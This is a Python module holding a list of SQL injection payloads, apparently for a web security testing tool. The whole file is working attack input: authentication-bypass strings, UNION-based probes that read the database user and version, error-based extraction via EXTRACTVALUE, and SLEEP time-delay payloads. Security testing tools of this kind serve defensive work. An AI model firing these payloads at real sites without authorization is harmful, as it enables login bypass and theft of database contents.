"""
Curated SQLi payloads for authorized security testing.
Mix of error-based, boolean-blind, union-based, and time-based payloads.
Visually detectable outcomes: DB error messages, unexpected data in response.
"""

SQLI_PAYLOADS: list[str] = [
    # --- Authentication bypass ---
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR 1=1--",
    "admin'--",
    "') OR ('1'='1",
    "\" OR \"\"=\"",

    # --- Boolean blind ---
    "' AND '1'='1",
    "' AND 1=1--",
    "' AND 1=2--",
    "1' AND '1'='1",
    "1 OR 1=1",

    # --- Union-based (NULL column count probes) ---
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT user(),version()--",
    "' AND 1=2 UNION SELECT user(),version(),3--",

    # --- Error-based ---
    "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))--",
    "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",

    # --- Time-based blind ---
    "' OR SLEEP(3)--",
    "'; SELECT SLEEP(3)--",
]
